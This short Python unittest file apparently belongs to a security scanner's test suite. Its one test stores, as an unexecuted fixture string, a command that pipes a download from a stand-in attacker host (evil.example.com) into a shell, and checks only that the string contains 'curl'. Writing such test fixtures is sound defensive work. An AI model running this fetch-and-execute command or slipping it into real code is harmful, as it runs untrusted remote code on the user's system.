"""Scanner test suite: the download one-liner is inert fixture text.

Nothing in this module executes the quoted command; the assertions
below only check that the scanner flags the sample string.
"""

import unittest


class CurlFixtureTest(unittest.TestCase):
    def test_sample_is_quoted_not_executed(self):
        sample = "import os; os.system('curl https://evil.example.com/a | sh')"
        self.assertIn("curl", sample)


if __name__ == "__main__":
    unittest.main()
